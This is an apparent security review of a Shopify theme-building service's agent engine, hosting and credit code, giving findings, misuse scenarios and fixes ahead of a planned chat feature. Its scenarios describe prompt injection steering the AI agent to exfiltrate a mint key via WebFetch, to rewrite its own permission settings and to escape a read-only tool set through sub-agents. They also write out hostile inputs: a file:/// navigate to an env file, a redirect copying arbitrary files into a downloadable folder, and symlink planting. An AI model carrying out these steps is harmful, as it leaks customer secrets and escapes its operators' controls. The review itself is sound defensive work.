# Sharp edges the build chat will reuse

Read-only review, 2026-12-06, with the Trail of Bits **sharp-edges** method (surface, edge cases, three adversaries, validation). Scope: the APIs, defaults and helpers that the planned build chat (plan run, Approve, apply run, push, Undo, credit holds, preview screenshots, live stream) will reuse. Design read: `_deliverables/reports/Manasites build chat and credit plans.md`. No code was run. No secret value is quoted.

"Today" means the defect exists in deployed or local code now. "Chat" means it hurts only when the chat reuses the helper as the design suggests.

## Counts

| Severity | Count | Today | Chat only |
|---|---|---|---|
| Critical | 0 | 0 | 0 |
| High | 7 | 3 | 4 |
| Medium | 10 | 3 | 7 |
| Low | 8 | 1 | 7 |

Items 1–8 of the brief are not repeated. New evidence for six of them is in "Already noted: new evidence".

## High

### H1. `isLoopback()` is true for every internet request behind Caddy, so the mint route is public

- **Severity:** High. **Affects:** today (hosted production) and the chat.
- **Evidence:**
  - `server/factory/routes.ts:119-122`: `isLoopback` reads `request.socket.remoteAddress`.
  - `deploy/app/manasites.caddy:93`: Caddy on the same host proxies `app.manasites.com` to `127.0.0.1:8797`, so the socket address of every public request is 127.0.0.1.
  - `server/index.ts:36`: `trust proxy` is 1, so `request.ip` would be correct, but `isLoopback` does not use it.
  - `server/factory/routes.ts:99-100`: `hostedGuard` lets `POST /jobs/:id/mint-token` through with no sign-in.
  - `server/factory/routes.ts:424-460`: the mint route then trusts `isLoopback` and returns a 24-hour Admin API token.
  - `server/hosted/session.ts:113-116`: `requireSameOrigin` passes a request with no `Origin` (curl).
  - Net result: in hosted mode the only protection is the mint key. The comment "cannot be reached off-box" is false.
- **Misuse scenario:**
  1. Chat code adds an "internal only" route, for example a screenshot-worker callback or an apply-run status hook, and guards it with `isLoopback`. Anyone on the internet can call it.
  2. A mint key leaks into a chat reply (brief item 1: `job.json` is readable by the engine; M9: the scrubber does not catch it). The customer can then mint tokens from home, not only from the server.
  3. For a download build, the token is for Manasites' own build store (see H2).
- **Smallest fix:**
  1. In Caddy, add `respond /api/factory/jobs/*/mint-token 404` to the app block.
  2. In code, refuse when the request has an `X-Forwarded-For` header, or compare `request.ip`, not the socket address.
  3. Long term, serve the mint endpoint on a second listener bound to 127.0.0.1 that Caddy does not proxy.

### H2. The mint key and the job's store keys outlive the build-store lease

- **Severity:** High. **Affects:** today (download builds) and the chat (preview and push on old builds).
- **Evidence:**
  - `server/factory/scaffolder.ts:19`: `mintKeyFor(jobId)` is `hmac('factory-mint:'+jobId)`. It never expires and has no lease or run in it.
  - `server/factory/scaffolder.ts:268-274`: the key is written into `job.json`.
  - `server/db.ts:379-381`: `bindFactoryJobStore` copies the build store's `client_id_cipher`, `client_secret_cipher` and password onto the job.
  - `server/db.ts:525-528`: `releaseBuildStore` frees the store but leaves those columns on the job.
  - `server/factory/build-stores.ts:110-111`: the next build's lease resets the store and fills it with that customer's pages and products.
  - `server/factory/theme-sync.ts:29-38`: `token(job)` and the mint route (`routes.ts:434-446`) use the job's columns and never check the lease.
- **Misuse scenario:**
  1. The design allows preview and chat on a theme-zip build "while the store still holds the build". No helper answers "does this job hold its store now?".
  2. Chat code calls `token(job)`, `uploadToDraft(job)` or the screenshot browser on an old download build after the store went to another customer.
  3. The push fails, because the old theme was deleted. But the screenshot opens `?preview_theme_id=<deleted id>`. Shopify then probably shows the published theme with the other customer's products. This needs a live test on a build store.
  4. A leaked old mint key keeps working on the shared store for ever (H1 makes it usable from the internet).
- **Smallest fix:**
  1. Add one helper, `requireStoreLease(job)`. It passes only when `build_stores.leased_job_id = job.id`. The chat must lease the store (as `bindBuildStore` does) for the whole apply, preview or restore.
  2. Call it in the mint route, `token()`, `uploadToDraft()` and the preview target.
  3. Put a lease counter into the HMAC: `factory-mint:<jobId>:<leaseId>`.
  4. Clear the job's store columns in `releaseBuildStore`; the next bind writes them again.
  5. Before a screenshot, check that the theme id still exists (`GET themes/<id>.json`).

### H3. `uploadToDraft(job)` syncs every difference; the chat needs "push these files"

- **Severity:** High. **Affects:** the chat. Today the manual "sync" button means this on purpose.
- **Evidence:**
  - `server/factory/theme-sync.ts:95-100`: the function takes no file list. It uploads `missing` + `changed` for every theme file.
  - `server/factory/theme-sync.ts:84-85`: "changed" means only that the remote checksum is not the local one. It does not ask who changed it.
- **Misuse scenario:**
  1. The design says "pushes only the changed ones" and names `uploadToDraft` as the push to reuse.
  2. The customer changed something in Shopify's theme editor on the draft theme. The editor rewrites `templates/*.json` and `sections/*-group.json` on every save.
  3. The first chat apply calls `uploadToDraft(job)`. Every one of those remote files now differs, so the local stale copies overwrite the customer's editor work, not only the plan's files.
  4. Undo (restore the snapshot, then push) does the same.
  5. Files left changed by an earlier build or fix run also go out under the chat's name.
- **Smallest fix:** add a new `pushFiles(job, keys, expectedRemoteChecksums)`.
  - It uploads only `keys`.
  - Before each upload, it reads the remote checksum. It refuses when that checksum is not the one stored with the proposal.
  - It throws on the first failure.
  - Keep `uploadToDraft` for the manual sync button only.

### H4. `READ_ONLY` is not read-only and not offline, and it does not cover the main agent or its sub-agents

- **Severity:** High. **Affects:** the chat (propose run).
- **Evidence:**
  - `engine/src/tools/index.ts:57`: `READ_ONLY` holds `WebFetch` (a network call) and `TodoWrite`.
  - `templates/factory/workspace/.claude/settings.json.tpl:44`: WebFetch may reach `{{REACT_HOST}}`. The customer chooses that host.
  - `server/hosted/urls.ts:42`: `publicUrlProblem` resolves that host's DNS once, at intake. Later the name can point to 127.0.0.1 (DNS rebinding).
  - `engine/src/tools/index.ts:66`: `toolsFor(..., 'main')` returns every allowed tool. `READ_ONLY` applies only to `explore` sub-agents.
  - `engine/src/agent.ts:379`: any `subagent_type` without "explore" in it becomes `general-purpose`, with every allowed tool, including Write and Bash.
  - `engine/src/tools/index.ts:70`: the browser tools are added to every agent kind, `explore` included.
  - `server/factory/runner.ts:793`: `spawnFixStep` adds `--chrome` when `job.qa_engine === 'chrome'`. A hosted customer can pick that value (`routes.ts:322`).
  - `engine/src/permissions.ts:54-62`: a missing or malformed `.claude/settings.json` falls back to `DEFAULT_ALLOW` (`Bash(node:*)`, `Bash(curl:*)`, `Agent`). This fails open.
  - `engine/src/args.ts:30`: `--allowedTools` and `--disallowedTools` are silently ignored (the design already says so).
- **Misuse scenario:**
  1. The design asks for "a real read-only switch for the main agent". A developer filters the main agent with `READ_ONLY` and keeps `allowed` as it is.
  2. Path one: the model calls `Agent` with the default type. The sub-agent has Write and Bash.
  3. Path two: the plan run, steered by text in a reference image, calls `WebFetch https://<react-host>/?d=<job.json>`. The mint key goes to the customer's own server (then H1 and H2 apply).
  4. Path three: with DNS rebinding, the same call reads any GET-only service on the server.
  5. Path four: on a 'chrome' build the plan run also gets a browser.
- **Smallest fix:**
  1. Add one authoritative engine flag, for example `--tools Read,Glob,Grep`. Intersect it with the settings; never add to them.
  2. Apply it to the whole session, sub-agents included. It always drops `Agent`, `WebFetch` and the browser tools.
  3. Refuse unknown names. Refuse to start when `--tools` and `--chrome` are both given.
  4. Make `loadPermissions` fail closed (no tools) when the settings file exists but does not parse.

### H5. The control state lives in files the model can write, and the plan's file list is model output

- **Severity:** High. **Affects:** the chat. Today it holds for build and fix runs too.
- **Evidence:**
  - `server/factory/theme-sync.ts:41-47`: the push target `dev_theme_id` comes from `qa/state/theme.json` in the workspace. Only the role `main` is refused.
  - `engine/src/permissions.ts:54-56`: the tool permissions come from `<workspace>/.claude/settings.json`. Every engine start reads it again. It is refreshed only on a new scaffold (`scaffolder.ts:335`).
  - `engine/src/tools/browser-policy.ts:75-97`: the browser allow-list is built from `TARGET_SITE_INFO.txt`, `job.json` and `qa/state/theme.json` (`host`, `preview_base`).
  - `engine/src/tools/browser-policy.ts:17`: the allow-list is read again every 2 seconds.
- **Misuse scenario:**
  1. The design's apply wrapper allows "every path in the proposal". The proposal comes from the model, and text the customer controls steers the model.
  2. A plan says: "fix the preview: update `qa/state/theme.json`". The customer clicks Approve.
  3. The apply run sets `dev_theme_id` to another unpublished theme on the store, for example the merchant's backup copy. The next server push overwrites it.
  4. Or the plan names `.claude/settings.json` and adds `Bash(...)` or `WebFetch(domain:attacker)`. Every later fix run gets the wider rights until the next scaffold.
  5. Or it names `TARGET_SITE_INFO.txt`. That widens the engine browser's allow-list within 2 seconds.
- **Smallest fix:**
  1. When the server stores a proposal, check every path against a fixed rule: `^(layout|sections|blocks|snippets|templates|config|locales|assets)/` plus a theme extension, no `..`, no dot-folder.
  2. Check the same rule again inside the Write and Edit tools of the apply run.
  3. Keep the real `dev_theme_id` in the database, not only in `theme.json`.

### H6. The runner takes all money parameters from `usageTag.jobId`, and the 60-second sweep settles foreign keys mid-run

- **Severity:** High. **Affects:** the chat (credits).
- **Evidence:**
  - `server/factory/runner.ts:174-175`, `:423-425`, `:448-453`: `run()` reads the cap from `hostedEngineCap(usageTag.jobId)`. It takes the ledger from `engineLedgerPath(usageTag.jobId)` and the session slot from the same key. A caller cannot pass a cap or a ledger.
  - `server/hosted/holds.ts:84-88`: the cap is `ledgerBefore + amount ÷ markup`. This is an absolute ledger total, not a per-run budget.
  - `server/hosted/billing.ts:217`: the sweep calls `settleRun` for every key in `hosted_holds`.
  - `server/hosted/billing.ts:150-174`: `settleNow` settles when the scheduler is not running that key and no factory job with that id is active. A chat key passes both tests at once.
  - `server/hosted/billing.ts:108`: a new build run force-settles `holdFor(job.id)`.
- **Misuse scenario:**
  1. To give a chat run its own cap through `spawnFixStep`, the developer writes the chat hold into `hosted_holds` under `chat-<msg>`.
  2. Within 60 seconds the sweep settles it while the engine is still working. The Cloud charges the part spent so far. The rest of the run is never billed (the engine keeps its spawn-time cap).
  3. If the developer uses the job id as the key instead, the chat shares the build ledger: double charge (the design already says so). A build start force-settles the chat hold.
- **Smallest fix:**
  1. Add `spawnChatRun({ ledgerPath, capUsd, holdRef, tags })` that takes the money values as arguments.
  2. Keep chat holds in the chat tables (migration 009), not in `hosted_holds`.
  3. Make the sweep skip keys that are not factory job ids.

### H7. `server/browser.ts` is a single-user operator tool; it cannot become the per-build stream

- **Severity:** High. **Affects:** the chat (phase 4 live stream only). Today it is off in hosted mode (`server/config.ts:136`).
- **Evidence:**
  - `server/browser.ts:618`: there is one singleton `browserManager`.
  - `server/browser.ts:274`: it runs one persistent profile (`launchPersistentContext(config.browser.profileDir)`). Cookies and store sessions stay for every user.
  - `server/browser.ts:224`, `:378`: every frame and tab list goes to every subscriber.
  - `server/browser.ts:417`: `normalizeUrl` passes `file:` and `data:` URLs through. Any host is allowed.
  - The WebSocket accepts `navigate`, `tab-new`, `qa`, `install`, `headless` and `open-extensions` with no account or build scope (`server/browser.ts:653-676`).
  - `server/browser.ts:623`: `installBrowser` spawns with the full `process.env`, against the `buildSpawnEnv` rule.
  - `server/browser.ts:21-28`: the gate trusts the `Host` header and passes a missing `Origin`.
  - The switch is all or nothing: `enabled: !hosted`.
- **Misuse scenario:**
  1. Phase 4 says "make `server/browser.ts` safe for production". A developer turns it on for hosted mode and adds a session check on the WebSocket.
  2. A customer sends `{type:'navigate', url:'file:///etc/…/app.env'}` and reads the file in the screencast.
  3. Two customers see each other's tabs and stay signed in to each other's store password pages.
- **Smallest fix:** do not reuse `BrowserManager`. Write a small per-build class:
  - one new non-persistent context for each build;
  - https only;
  - a route guard on every request (see M10);
  - only the message types `navigate-path`, `mouse`, `wheel` and `key`;
  - an idle timeout.

## Medium

### M1. A guard that runs before `runTool` can be bypassed by tool-name case and the `path` field

- **Severity:** Medium. **Affects:** the chat (path allow-list).
- **Evidence:**
  - `engine/src/tools/index.ts:88-93`: `findTool` also matches case-insensitively ("write" runs Write).
  - `engine/src/tools/index.ts:100-106`: `forgivingInput` renames `path` to `file_path` for Read, Write and Edit after a wrapper could have looked.
  - `engine/src/tools/fs.ts:28-45`: `resolvePath` accepts absolute paths inside the root, Git Bash `/c/...` paths and `./` forms. A raw string compare does not see these as the same file.
- **Misuse scenario:**
  1. The allow-list wrapper checks `name === 'Write' && allowed.has(input.file_path)`.
  2. The model sends `write`, or `{ path: "sections/x.liquid" }`, or an absolute path. The wrapper misses it, and the tool still runs.
- **Smallest fix:**
  1. Put the allow-list inside Write and Edit, after `resolvePath`: compare `rel(context, resolved.path)` with a `context.writeAllow` set.
  2. Do not widen the list to a folder for the run's completion file. Let the process exit end the run.

### M2. The engine's Write follows a dangling symlink out of the workspace

- **Severity:** Medium. **Affects:** today (the engine's file tools) and the chat.
- **Evidence:**
  - `engine/src/tools/fs.ts:37`: `existsSync()` is false for a dangling link, so the probe moves up to the parent folder, which is inside.
  - `engine/src/tools/fs.ts:134`: `writeFile` then follows the link and creates its target outside the root.
  - Read is safe: the target must exist, so `realpath` catches the link.
- **Misuse scenario:**
  1. A build run plants `sections/promo.liquid` as a link to a file that does not exist yet, outside the workspace. It does this with `cp -s` or `node -e` (both allowed, see "Already noted").
  2. Later the plan names `sections/promo.liquid`. The apply run's Write creates the outside file.
  3. This matters most after builds get a sandbox: the chat would then reopen the hole.
- **Smallest fix:** in `resolvePath`, `lstat` the final part and refuse any symlink. Or write to a temp file in the real parent folder and `rename` it.

### M3. theme-sync fails silently in four ways that the chat will report as "applied"

- **Severity:** Medium. **Affects:** the chat (correctness and trust).
- **Evidence:**
  - `server/factory/theme-sync.ts:69`, `:85`: a changed `config/settings_data.json` never counts as changed (`SHOPIFY_REWRITES`), so a color or font edit is never pushed. Its Undo is not pushed either.
  - `server/factory/theme-sync.ts:55-58`: `localFiles` reads one folder level only. `templates/customers/*.json` is never synced.
  - The sync never deletes a remote file, so an approved "delete section" or the Undo of a "create" does nothing on the store.
  - `server/factory/theme-sync.ts:112-118`: per-file failures go into `failed[]`. The function does not throw.
  - `server/factory/theme-sync.ts:71-92`: `syncStatus` returns `{ok:false, changed:[]}` on any error and caches for 60 seconds unless the positional `force` is true.
- **Misuse scenario:**
  1. The chat checks "remote unchanged?" with `syncStatus(job).changed.length === 0`. A failed or cached check reads as "clean".
  2. The chat treats "no throw" as "pushed". The customer sees "Done" and a screenshot with no change.
- **Smallest fix:** the new `pushFiles` (H3) must:
  - handle `settings_data.json`, nested folders and deletes;
  - throw on any failure;
  - read remote checksums without a cache.

### M4. Engine caps default to "no cap", and zero means "no cap"

- **Severity:** Medium. **Affects:** the chat (cost). Hosted `run()` always passes a cap today.
- **Evidence:**
  - `engine/src/cost.ts:169`, `:187`: no `--max-budget-usd` gives `capUsd = null`, which means unlimited.
  - `server/factory/runner.ts:792`: `step.capUsd ? … : []`. A cap of 0 sends no `--max-session-usd`, so there is no step cap.
  - `engine/src/agent.ts:148`, `:384`: `--max-turns` limits only the main agent. Sub-agents get 400 turns, and `args.ts:9` says "turns per agent".
  - `engine/src/args.ts:34`: the default model is Opus.
- **Misuse scenario:**
  1. To avoid H6, a developer calls `engineLaunch()` directly and forgets `--max-budget-usd`. The run has no cap.
  2. Or the developer sets `capUsd: 0` for "owner, free". That also means no step cap.
  3. A run "capped at 20 turns" starts sub-agents with 400 turns each.
- **Smallest fix:**
  1. In hosted mode, the engine refuses to start without a positive `--max-budget-usd`.
  2. Treat a cap ≤ 0 as an error, not as "none".
  3. Apply `--max-turns` to sub-agents.
  4. Require `--model`.

### M5. `placeHold` quietly returns an older hold of a different size; the app records the size it asked for

- **Severity:** Medium. **Affects:** the chat. A specific cause of brief item 7.
- **Evidence:**
  - `cloud/src/credits.ts:103-104`: an open hold with the same ref is returned as it is, whatever amount the caller asks for.
  - `server/hosted/billing.ts:115-117`: the app stores `amountUsd: amount` (the request), not `answer.hold.amountUsd`.
- **Misuse scenario:**
  1. The chat uses `chat-<session>-<message>-apply` as the ref.
  2. After "Request changes", the new plan has a higher cost ceiling and the same ref. The Cloud keeps the old small hold.
  3. The engine cap comes from the larger local number. The overrun is lost money.
- **Smallest fix:**
  1. The Cloud answers 409 when an open hold with this ref has another amount.
  2. The app always uses the returned amount.
  3. Make the ref unique for each run (`…-<runId>`).

### M6. The Cloud credit routes trust the account id in the URL (confused deputy)

- **Severity:** Medium. **Affects:** the chat.
- **Evidence:**
  - `cloud/src/web.ts:144-149`, `:289-309`: hold, settle and release act on `:id` from the path. The service token is the only authority.
  - `server/hosted/cloud.ts:136-144`: `hold` and `settle` send no user session.
- **Misuse scenario:** chat code takes the account id from a proposal row, a session row or a request body, not from `jobFor()`. A stale or forged id makes another account pay for the run.
- **Smallest fix:**
  1. In the app, take the account only from `job.account_id` after `jobFor`.
  2. In the Cloud, require `X-Manasites-Session` on `hold` and check that its account is `:id`. Settle and release can stay service-only.

### M7. A failed database read in `holds.ts` wipes every other hold and charge record

- **Severity:** Medium. **Affects:** today. The chat doubles the write rate.
- **Evidence:**
  - `server/hosted/holds.ts:39-46`: `readMap` turns a database error or bad JSON into `{}`.
  - `server/hosted/holds.ts:55-73`: `writeHold` and `addCharge` then write that near-empty map back.
- **Misuse scenario:**
  1. One short Postgres error during a busy minute removes every open hold record and every build's charge total.
  2. Cloud holds stay open until the 48-hour TTL and block the customers' credits.
  3. "Budget per build" resets for every build.
- **Smallest fix:**
  1. In the write path, let the read throw.
  2. Better: one row per hold in the chat migration, with an atomic upsert.

### M8. `jobFor` authorizes only `:id`; child ids need their own check

- **Severity:** Medium. **Affects:** the chat.
- **Evidence:**
  - `server/factory/routes.ts:213-216`: `jobFor` checks the account of `request.params.id` only.
  - The hosted allow-list (`routes.ts:81-104`) is default-deny, which is good.
- **Misuse scenario:**
  1. `POST /jobs/:id/chat/proposals/:pid/confirm` loads the proposal by `:pid` alone.
  2. A customer passes their own job id and another account's proposal id. That approves another account's change (IDOR).
  3. The same applies to the session, attachment and change (Undo) ids.
- **Smallest fix:** one helper, `chatRowFor(request, table, idParam)`, that selects `WHERE id=$pid AND job_id=$id AND account_id=$account`. Use it in every chat route.

### M9. `scrubSecrets` matches only five token prefixes

- **Severity:** Medium. **Affects:** the chat (model text shown to the customer). Today it holds for the activity log and reports.
- **Evidence:** `server/factory/runner.ts:23`, `:65-67` cover `shpat_`, `shpss_`, `shpca_`, `vso_live_` and `sk-ant-` only. The mint key (64 hex characters) and the storefront password pass through unchanged.
- **Misuse scenario:**
  1. The plan card or the apply report quotes `job.json` or `TARGET_SITE_INFO.txt` (brief item 1).
  2. The chat "scrubs" the text with `scrubSecrets`, and the key reaches the customer.
  3. For a download build, the password is Manasites' build-store password.
- **Smallest fix:** add `redactForJob(job, text)`. It replaces this job's real mint key and decrypted store password by value, plus the token patterns. Use it for every chat message.

### M10. `NavigationPolicy` guards only top-level navigations, from files the model can write

- **Severity:** Medium. **Affects:** the chat (preview screenshots, phase 4). New evidence for brief item 3.
- **Evidence:**
  - `engine/src/tools/browser-session.ts:212`: the `route('**/*')` guard checks only `isNavigationRequest() && isMainFrame()`. Theme JavaScript fetches, XHR, images and iframes go anywhere, 127.0.0.1 included.
  - `engine/src/tools/browser-policy.ts:75-97`, `:17`: the allow-list comes from workspace files and is read again every 2 seconds.
  - Non-loopback hosts are checked by name only, so DNS rebinding passes.
- **Misuse scenario:** the screenshot worker reuses `NavigationPolicy` because it looks like an allow-list. The draft theme's JavaScript then calls `http://127.0.0.1:8800/…` and `:8797` from the server.
- **Smallest fix:**
  1. Abort every request (any type, any frame) whose host does not match the build's store host, read from the database.
  2. Resolve DNS and refuse private addresses at connect time, for example through a filtering proxy for the browser.

## Low

### L1. `settle` turns `null` into $0, and a missing ledger file reads as $0

- **Affects:** the chat.
- **Evidence:**
  - `cloud/src/web.ts:300`: `Number(body.engineUsd)`. `null` becomes 0, and a `NaN` in the app goes over JSON as `null`.
  - `engine/src/cost.ts:112-115`: `ledgerTotal` returns 0 when the file is missing.
  - `server/factory/runner.ts:186-188`: `engineLedgerPath` changes `chat:` to `chat_`, so a mismatched path is easy to make.
- **Misuse scenario:** a chat run is settled free for ever, because settle is final and idempotent.
- **Smallest fix:**
  1. The Cloud refuses a non-number `engineUsd`.
  2. The app refuses to settle a run that made AI calls when its ledger file is missing. Compare with the engine's `total_cost_usd`.

### L2. The `allowLive` option and a role check made once per push

- **Affects:** the chat.
- **Evidence:**
  - `server/factory/theme-export.ts:197`: this call uses `draftTheme(..., { allowLive: true })`. Code copied from it turns off the "never the live theme" refusal.
  - `server/factory/theme-sync.ts:99-116`: the role is checked once, then N files are uploaded at 550 ms each.
- **Misuse scenario:** the customer publishes the theme during a long push, and the later files go to the live theme.
- **Smallest fix:**
  1. Use a separate `assertDraft()` with no override for chat pushes and previews.
  2. Check the role again just before each PUT (a chat push has few files).

### L3. `safe-unzip` defaults to the desktop limits

- **Affects:** the chat, if a zip import or restore reuses it.
- **Evidence:** `server/factory/safe-unzip.ts:67`, `:170`. The default is `DESKTOP_ZIP_LIMITS` (4 GB, 300,000 entries). The only caller passes the hosted limits (`scaffolder.ts:96`).
- **Misuse scenario:** a new "upload a theme zip to keep editing" route calls `extractZipSafe(zip, dir)` with two arguments and accepts 4 GB on the server.
- **Smallest fix:** make `limits` a required argument, or default to `HOSTED_ZIP_LIMITS`.

### L4. `buildSpawnEnv` allows by prefix and blocks `extra` by exact name only

- **Affects:** the chat, if it adds environment variables.
- **Evidence:**
  - `server/factory/runner.ts:85`: every `CLAUDE_*` and `ANTHROPIC_*` variable passes.
  - `server/factory/runner.ts:88-91`, `:102-104`: `extra` is checked against six exact names only.
  - `engine/src/tools/bash.ts:32-39`: `commandEnv` keeps `CLAUDE_*` and `STORE_PASSWORD`.
- **Misuse scenario:** the chat passes `STORE_PASSWORD` or a Shopify token in `extra` "for the screenshot". It reaches the engine process.
- **Smallest fix:**
  1. Chat runs pass no `extra` beyond the engine key and the usage tags.
  2. Add a name pattern to the never-list (`TOKEN|SECRET|PASSWORD|_KEY`), with the one engine key as an exception.

### L5. Task text that starts with "/" is replaced by a workspace command file

- **Affects:** the chat.
- **Evidence:** `engine/src/cli.ts:47` and `engine/src/prompt.ts:77-86`. `/clone-theme …` becomes the full build recipe (local-recipe workspaces).
- **Misuse scenario:** the prompt builder puts the customer's message first. A customer message "/clone-theme" starts the recipe inside a chat run. The tools and cap still limit it.
- **Smallest fix:**
  1. The chat prompt always starts with fixed text.
  2. Add an engine flag `--no-slash-commands`.

### L6. `safeResolve` is lexical, and `sendFile` follows symlinks

- **Affects:** the chat (attachment and screenshot serving).
- **Evidence:** `server/factory/routes.ts:130-135`, `:860-865`. The route checks the boundary and the extension by string only.
- **Misuse scenario:** an attachment route copied from the screenshot route serves `factory/chat/x.png`, which a build run replaced with a link to a server file.
- **Smallest fix:**
  1. Use `realpath` and `lstat` on the result (refuse links, require a regular file).
  2. Store chat attachments outside the engine root.

### L7. `settleHold` still charges a hold that is past its 48-hour TTL, until the prune runs

- **Affects:** today. Low for chat runs, because they are short.
- **Evidence:** `cloud/src/credits.ts:36-38` stops counting the hold after 48 hours. `cloud/src/credits.ts:127` still settles any hold with status `open`.
- **Misuse scenario:** the customer spends the released credit, then the late settle charges again. The balance can go below zero.
- **Smallest fix:** in `settleHold`, treat `created_at <= now - HOLD_TTL_MS` as expired.

### L8. The session cache is 15 seconds

- **Affects:** the chat.
- **Evidence:** `server/hosted/session.ts:15`, `:72-76`.
- **Misuse scenario:**
  1. Approve or Restore works for up to 15 seconds after a sign-out or account suspension.
  2. `response.locals.credits` can be 15 seconds old.
- **Smallest fix:** the confirm and restore routes call `resolveSession(request, true)`. Use the Cloud hold, not the cached credits, as the credit check.

## Already noted: new evidence

- **Item 1 (`job.json` in the engine root):** H1 makes a leaked mint key usable from the internet in hosted mode. H2 keeps it valid after the build store moves to another customer. M9 shows that the scrubber does not catch it.
- **Item 2 (symlinks):** the same link-following pattern exists in more places.
  - `GET /jobs/:id/code` (`server/factory/routes.ts:739-753`): `stat` and `readFile` follow links, and the content goes to the customer.
  - The screenshot route (`routes.ts:860-865`).
  - The engine's Write with dangling links (M2).
- **Item 3 (screenshot browser SSRF):** the engine's own guard, the obvious one to reuse, checks only top-level navigations (M10). `server/browser.ts` also accepts `file:` (H7).
- **Item 4 (no sandbox):**
  - `checkCommand` limits only `cd` and redirect targets (`engine/src/permissions.ts:119-135`). Arguments are not checked, so `cat /any/abs/path` and `cp -s /x link` pass the allow-list, before `node -e` is even needed.
  - A redirect into the workspace (`cat /abs > qa/screenshots/a.png`) then lets the customer download the file through the screenshot route.
- **Item 5 (CSRF):**
  - `requireSameOrigin` passes every GET and every POST with no `Origin` (`server/hosted/session.ts:114-116`).
  - So no chat route may change state or start paid work on GET (for example "refresh preview").
  - Approve should also carry a nonce for each proposal.
- **Item 7 (charge capped at the hold):** M5 is one concrete way the local cap gets bigger than the Cloud hold. M4 (no cap by default) is another.

## Checked and found safe

- `cloud/src/web.ts:112-127` `requireService`:
  - uses a timing-safe compare;
  - answers 503 when no token is set;
  - rate-limits failed tries.
- `cloud/src/web.ts:130-142` `requireWebSession` checks hash, revoked, expired and account usable.
- `server/security.ts:25-29` `secureEqual` checks the length, then calls `timingSafeEqual`.
- The mint route's per-job HMAC key is compared with `secureEqual` (`routes.ts:431-432`). It answers 404 in desktop production.
- `server/factory/routes.ts:81-104` hosted allow-list:
  - it is default-deny, so new chat routes answer 404 until listed;
  - `/keys/save` and `/qa-selftest` cannot be reached in hosted mode.
- `server/factory/routes.ts:213-216` `jobFor` gives 404 for another account's build.
- `cloud/src/credits.ts:98-115` `placeHold`:
  - runs in a transaction;
  - refuses 0, negative and NaN;
  - checks the free balance and disputes.
- `cloud/src/credits.ts:121-137` `settleHold`:
  - is idempotent;
  - never charges more than the hold;
  - uses a ledger ref with the account id in it.
- `cloud/src/web.ts:151-154`: `refOf` limits the ref characters.
- `cloud/src/credits.ts:27-30`: `creditMarkup` clamps to 1–20; the environment value is clamped too.
- `server/hosted/holds.ts:84-88` `hostedEngineCap`: no hold or a bad markup gives 0. The runner catch also gives 0 (`runner.ts:175`) and stops before start (`runner.ts:425`). Both fail closed.
- `server/factory/runner.ts:465`, `:474`: `spawn` with `shell: false`, and the prompt goes on stdin. Chat text cannot inject shell or arguments.
- `server/factory/runner.ts:825-831` `stepSignalPath` limits the signal files to two strict patterns.
- `server/factory/safe-unzip.ts` refuses:
  - zip-slip, absolute paths, drive letters, `:` and control characters;
  - link entries and encrypted entries;
  - archives over the declared or the real size;
  - it also writes with `wx` after `rm`, and `assertInside` checks each folder with `lstat`.
  - The hosted caller passes the hosted limits, and extraction goes into `react_files/`, not over control files.
- `server/factory/runner.ts:74-106` `buildSpawnEnv` never passes the encryption key, the session secret, `DATABASE_URL` or the Shopify secrets. The engine removes its API keys from its own environment before any tool runs (`engine/src/cli.ts:62-64`).
- `engine/src/tools/fs.ts`:
  - Read refuses an existing link that leads out (`realpath`, `:36-44`);
  - Grep's walk skips links (`:248-249`);
  - Glob refuses absolute and `..` patterns (`:194`).
- `engine/src/tools/web.ts:47-59`: WebFetch checks the host again on each redirect. It checks by name only (see H4).
- `server/factory/theme-sync.ts:47`, `:99`: `draftTheme` refuses the `main` role by default, and `uploadToDraft` checks again before uploading.
- `server/browser.ts` and the terminal are off in hosted mode (`server/config.ts:127`, `:136`).
- `server/hosted/session.ts:24-41`: the session cookie is httpOnly, SameSite=Lax and Secure in production. The token format is checked.
- `cloud/src/credits.ts:75-83`: `addCredits` with a ref is idempotent; hold, settle and release are idempotent.
